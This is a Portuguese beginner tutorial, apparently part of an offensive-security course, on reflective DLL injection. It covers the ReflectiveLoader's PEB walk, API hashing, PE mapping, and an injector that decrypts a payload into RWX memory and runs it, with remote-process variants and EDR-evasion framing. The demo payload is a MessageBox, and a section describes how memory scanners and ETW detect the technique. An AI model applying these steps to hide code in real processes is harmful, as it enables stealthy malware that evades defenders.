# 📘 5.4 — Injeção de DLL Reflexiva (Reflective DLL Injection) — Nível Iniciante

> **Objetivo:** Entender o que é a Injeção de DLL Reflexiva (RDI), por que ela é mais furtiva que a injeção de DLL padrão, como funciona o `ReflectiveLoader` (mapeamento manual do PE), e como codar o injetor e a DLL reflexiva. Escrito para quem nunca ouviu falar de RDI, de `LoadLibrary` ou de mapeamento manual de PE.

---

## 🧩 1. O Conceito (com suas palavras)

Quando você **injeta uma DLL** em um processo usando `LoadLibrary`, o Windows **carrega a DLL** e a **registra** na lista de módulos do processo (`InMemoryOrderModuleList`). Qualquer EDR (ou ferramenta como `Process Hacker`) que enumere os módulos **vê** a DLL.

A **Injeção de DLL Reflexiva (RDI)** é uma técnica que carrega a DLL **sem chamar `LoadLibrary`**. Em vez disso, a DLL contém uma **exportação especial** chamada `ReflectiveLoader`, que é um **código independente de posição**. O `ReflectiveLoader` **mapeia a DLL na memória do zero**: analisa o PE, copia as seções, corrige a **tabela de importação (IAT)**, aplica as **relocações**, e chama o `DllMain`.

**Por que isso é importante?**
Porque a DLL **não aparece** na lista de módulos (`InMemoryOrderModuleList`). Nenhuma chamada a `LoadLibrary` aparece no rastreamento da API. Não é necessário **nenhum arquivo em disco** no contexto do processo de destino. Você só precisa dos **bytes brutos**: injete-os, crie uma thread, e pronto.

**Analogia:** A injeção padrão é como **entrar em uma festa pela porta principal** (todo mundo vê). A RDI é como **entrar pela janela do banheiro** (ninguém vê). A DLL está lá dentro, mas não está na lista de convidados.

---

## 🧠 2. A Lógica: Como o ReflectiveLoader Funciona (Passo a Passo)

O `ReflectiveLoader` é um **código C independente de posição** que carrega manualmente a DLL na memória em **6 etapas**.

### 2.1 Os Três Componentes

1. **DLL reflexiva (a payload):** uma DLL normal, compilada com o `ReflectiveLoader.c`. Ela exporta o `ReflectiveLoader`. Contém o seu `DllMain` e a payload.
2. **ReflectiveLoader (o carregador automático):** o código C que carrega a DLL na memória. Reside **dentro** da DLL como uma função exportada.
3. **Injetor (o carregador externo):** um processo que lê os bytes da DLL, aloca memória, copia os bytes, localiza o **offset do `ReflectiveLoader`** e inicia a execução.

### 2.2 O Fluxo de Injeção

```
[Injector]
  1. Lê os bytes da DLL (do disco, da memória ou embutidos)
  2. Descriptografa (AES-256, no exemplo)
  3. VirtualAlloc(RWX) no processo atual ou remoto
  4. WriteProcessMemory -> copia os bytes da DLL
  5. GetReflectiveLoaderOffset(payload) -> offset do ReflectiveLoader
  6. CreateThread(exec_mem + offset)
        |
        v
[ReflectiveLoader roda nesse thread]
  Passo 0: encontra o próprio endereço base
  Passo 1: resolve kernel32 / ntdll via PEB walk
  Passo 2: VirtualAlloc novo lar para a DLL
  Passo 3: copia cabeçalhos PE + seções
  Passo 4: corrige a tabela de importação (IAT)
  Passo 5: aplica relocações
  Passo 6: NtFlushInstructionCache -> DllMain(DLL_PROCESS_ATTACH)
        |
        v
[DLL ativa na memória, escondida da lista de módulos]
```

**Para injeção remota de processos**, substitua:
- `VirtualAlloc` → `VirtualAllocEx(hProcess, ...)`
- `WriteProcessMemory(GetCurrentProcess(), ...)` → `WriteProcessMemory(hProcess, ...)`
- `CreateThread` → `CreateRemoteThread(hProcess, ...)`

### 2.3 O Passo a Passo do `ReflectiveLoader`

**Passo 0 — Encontre o próprio endereço base:**
```c
__declspec(noinline) ULONG_PTR caller(VOID) { return (ULONG_PTR)_ReturnAddress(); }
```
O `_ReturnAddress()` fornece um endereço **dentro do código da DLL**. O `ReflectiveLoader` percorre a memória **de trás para frente**, byte a byte, verificando se há uma assinatura `MZ` + `NT` válida. Isso localiza o **início dos bytes da DLL na memória**.

**Por que não usar uma variável global?** Porque variáveis globais com endereços absolutos **quebram a independência de posição**. O truque do endereço de retorno **não requer realocações**.

**Passo 1 — Resolver APIs por PEB walk:**
Neste momento, `LoadLibrary` e `GetProcAddress` **não estão disponíveis**. O `ReflectiveLoader` resolve **4 funções** do zero:

| Função | Módulo |
| :--- | :--- |
| `LoadLibraryA` | `kernel32.dll` |
| `GetProcAddress` | `kernel32.dll` |
| `VirtualAlloc` | `kernel32.dll` |
| `NtFlushInstructionCache` | `ntdll.dll` |

**PEB walk:**
```
x64: GS:[0x60]  ->  PEB
x86: FS:[0x30]  ->  PEB
PEB->pLdr  ->  PEB_LDR_DATA
PEB_LDR_DATA->InMemoryOrderModuleList  ->  walk entries
```
Cada entrada é um `LDR_DATA_TABLE_ENTRY`. Pegue `BaseDllName`, calcule um **hash** (rotacionando e acumulando cada caractere, normalizando para maiúsculas). Compare com `KERNEL32DLL_HASH` e `NTDLLDLL_HASH`.

Após encontrar a base do módulo, percorra a **tabela de exportação** e calcule o hash de cada nome de função exportada. Compare com `LOADLIBRARYA_HASH`, `GETPROCADDRESS_HASH`, `VIRTUALALLOC_HASH`, `NTFLUSHINSTRUCTIONCACHE_HASH`.

**Por que usar hashes?** A ausência de literais de string no carregador significa que **não haverá strings legíveis** no binário para detecção ou análise estática.

**Passo 2 — Alocar nova memória para a DLL:**
```c
uiBaseAddress = pVirtualAlloc(
    NULL,
    OptionalHeader.SizeOfImage,
    MEM_RESERVE | MEM_COMMIT,
    PAGE_EXECUTE_READWRITE
);
```
A DLL será **totalmente mapeada** aqui. `SizeOfImage` é o tamanho virtual total da DLL carregada.

**Passo 3 — Copiar seções do PE:**
Primeiro, copia os cabeçalhos PE. Em seguida, itera `IMAGE_SECTION_HEADER` pelas entradas:
```c
for each section:
    dst = uiBaseAddress + section->VirtualAddress;
    src = uiLibraryAddress + section->PointerToRawData;
    memcpy(dst, src, section->SizeOfRawData);
```
Após esta etapa, a DLL está **estruturalmente na memória**, mas com uma **IAT corrompida** e **endereços absolutos incorretos**.

**Passo 4 — Corrigir a tabela de importação (IAT):**
Itera `IMAGE_IMPORT_DESCRIPTOR`:
```c
for each imported DLL:
    hModule = pLoadLibraryA(importedDllName);
    for each function:
        if (importByOrdinal)
            *(IAT entry) = hModule + ordinalLookup;
        else
            *(IAT entry) = pGetProcAddress(hModule, functionName);
```
Após esta etapa, todos os ponteiros de função na IAT apontam para os **endereços corretos**.

**Passo 5 — Aplicar relocações:**
A DLL foi compilada com um **endereço preferencial** (`ImageBase`). Como ela foi carregada em um **endereço diferente**, todos os endereços absolutos incorporados no código precisam ser ajustados.
```c
delta = uiBaseAddress - OptionalHeader.ImageBase;
// Para cada IMAGE_REL_BASED_DIR64 (x64):
*(ULONG_PTR*)(pageVA + offset) += delta;
```

**Passo 6 — Chamar DllMain:**
```c
pNtFlushInstructionCache((HANDLE)-1, NULL, 0);
DllMain((HINSTANCE)uiBaseAddress, DLL_PROCESS_ATTACH, NULL);
```
O `NtFlushInstructionCache` **limpa o cache de instruções** para que a CPU veja as páginas de código corrigidas. Em seguida, `DllMain` é chamada e a payload é executada.

### 2.4 Os Requisitos de Código Independente de Posição

O `ReflectiveLoader` é **PIC**. As restrições do compilador e do linker são:

| Requisito | Motivo |
| :--- | :--- |
| `__declspec(noinline)` em `caller()` | Não deve ser inlined, ou o endereço de retorno está incorreto. |
| Nenhuma tabela de salto gerada por `switch` | As tabelas de salto usam endereços absolutos. |
| Nenhuma variável global com endereços absolutos | Quebra a independência de posição. |
| Nenhum literal de string no carregador | Evita strings legíveis (e corrige as dependências). |
| Compilar com `/O2 /Ob1` (MSVC) ou equivalente | Comportamento correto de inlining. |

---

## 💻 3. O Código: ReflectiveLoader e o Injetor (Linha por Linha)

### 3.1 A DLL Reflexiva (a payload)

```cpp
// Reflective DLL payload
BOOL execute() {
    MessageBoxA(NULL, "Hello from Reflective DLL!", "Reflective DLL Injection", MB_OK);
    return TRUE;
}

extern "C" HINSTANCE hAppInstance;

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason) {
    case DLL_PROCESS_ATTACH:
        hAppInstance = hinstDLL;
        CreateThread(0, 0, (LPTHREAD_START_ROUTINE)execute, 0, 0, 0);
        break;
    }
    return TRUE;
}
```

**O que cada linha faz:**
- `BOOL execute()` → a função que será executada quando a DLL for carregada.
- `DllMain` → o ponto de entrada da DLL. No `DLL_PROCESS_ATTACH`, ele cria uma thread que executa `execute()`.
- `extern "C" HINSTANCE hAppInstance` → variável global que guarda o handle da DLL.

**Atenção:** a DLL deve ser compilada **junto** com o `ReflectiveLoader.c` (do projeto de `stephenfewer`). A DLL resultante **exporta** o `ReflectiveLoader`.

### 3.2 O Injetor (o carregador externo)

```cpp
// 1. Aloca memória RWX
exec_mem = VirtualAlloc(0, payload_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

// 2. Descriptografa (AES-256, no exemplo)
AESDecrypt((char*)payload, payload_len, (char*)key, sizeof(key));

// 3. Copia os bytes da DLL
WriteProcessMemory(GetCurrentProcess(), exec_mem, payload, payload_len, 0);

// 4. Encontra o offset do ReflectiveLoader nos bytes crus
RefLdrOffset = GetReflectiveLoaderOffset(payload);

// 5. Calcula o endereço de entrada da thread
LPVOID finalAddr = (LPVOID)((ULONG_PTR)exec_mem + RefLdrOffset);

// 6. Executa
th = CreateThread(0, 0, (LPTHREAD_START_ROUTINE)finalAddr, 0, 0, 0);
Sleep(5000); // deixa o ReflectiveLoader mapear a DLL
WaitForSingleObject(th, INFINITE);
```

**O que cada linha faz:**
- `VirtualAlloc(..., PAGE_EXECUTE_READWRITE)` → aloca memória RWX.
- `AESDecrypt(...)` → descriptografa o payload (se estiver criptografado).
- `WriteProcessMemory(...)` → copia os bytes da DLL para a memória alocada.
- `GetReflectiveLoaderOffset(payload)` → encontra o **offset** do `ReflectiveLoader` nos bytes crus.
- `finalAddr = exec_mem + RefLdrOffset` → calcula o endereço de entrada.
- `CreateThread(...)` → executa o `ReflectiveLoader`.

### 3.3 `GetReflectiveLoaderOffset`

O injetor precisa **encontrar o `ReflectiveLoader`** nos bytes crus da DLL (antes de a DLL ser carregada). Isso significa examinar os **bytes PE crus** (não uma imagem mapeada), então **endereços virtuais não são válidos**.

**O que a função faz:**
- Analisa `IMAGE_DOS_HEADER` e `IMAGE_NT_HEADERS` a partir do buffer cru.
- Localiza `IMAGE_DIRECTORY_ENTRY_EXPORT` a partir do `OptionalHeader.DataDirectory`.
- Converte o RVA do diretório de exportação em **file offset** usando `Rva2Offset`.
- Percorre `AddressOfNames` (file offsets).
- Compara cada nome de exportação com `"ReflectiveLoader"` usando `strcmp`.
- Usa a posição ordinal do nome correspondente para indexar `AddressOfFunctions`.
- Retorna `Rva2Offset(functionRVA)` — o **file offset** do `ReflectiveLoader`.

**O valor retornado é um file offset, não um VA.** A entrada da thread fica assim:
```
exec_mem + GetReflectiveLoaderOffset(payload)
```

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** a DLL reflexiva (com o `ReflectiveLoader.c`).
2. **Compile** o injetor.
3. **Rode** o injetor. A `MessageBox` ("Hello from Reflective DLL!") deve aparecer.
4. **Abra o `Process Hacker`** e veja a lista de módulos do processo. A DLL **não** deve aparecer na lista.
5. **Conclusão:** Se a `MessageBox` apareceu e a DLL não está na lista de módulos, você **entendeu** a RDI.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **O `ReflectiveLoader` não é encontrado:** verifique se a DLL exporta o `ReflectiveLoader` (use `dumpbin /exports`).
- **A DLL não carrega:** verifique se o `GetReflectiveLoaderOffset` está calculando o offset correto (o `Rva2Offset` precisa converter o RVA para file offset).
- **O EDR vê:** a **análise forense de memória** (`VirtualQueryEx`) pode encontrar regiões `MEM_PRIVATE` + `PAGE_EXECUTE_READWRITE` com assinatura PE (`MZ`/`PE\0\0`) que **não correspondem** a nenhum módulo. Ferramentas como **PE-Sieve**, **Moneta** e **Volatility3** (`windows.malfind`) detectam isso. A **detecção em nível de API** vê `VirtualAlloc` com `PAGE_EXECUTE_READWRITE` (sinal alto), `CreateThread` com endereço inicial em uma região que não é de imagem, e a **ausência de `LoadLibrary`** para uma DLL que parece estar ativa. O **ETW-TI** registra `NtAllocateVirtualMemory` com `PAGE_EXECUTE_READWRITE`, `NtCreateThreadEx` onde o `StartAddress` não está dentro de nenhum módulo carregado, e `NtWriteVirtualMemory` seguido de criação de thread no endereço escrito. **YARA / assinaturas de varredura de memória** detectam a função `ReflectiveLoader` (sequências de bytes características do código de parsing PE), o padrão de PEB walk (leituras de `GS`/`FS` + aritmética de ponteiros) e o `_ReturnAddress` percurso em loop de caminhada invertida.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **PE-Sieve / Moneta:** estude como essas ferramentas detectam DLLs reflexivas na memória.
- **Carregadores alternativos:** estude carregadores que não usam `VirtualAlloc` + `CreateThread` (ex: APC injection, module stomping).
- **ReflectiveLoader em C++:** estude a implementação do `ReflectiveLoader` em C++ (mais fácil de entender que o C original).
- **Syscalls indiretas:** combine a RDI com as técnicas de syscall indireta (módulo 4.7) para evitar os hooks do EDR.

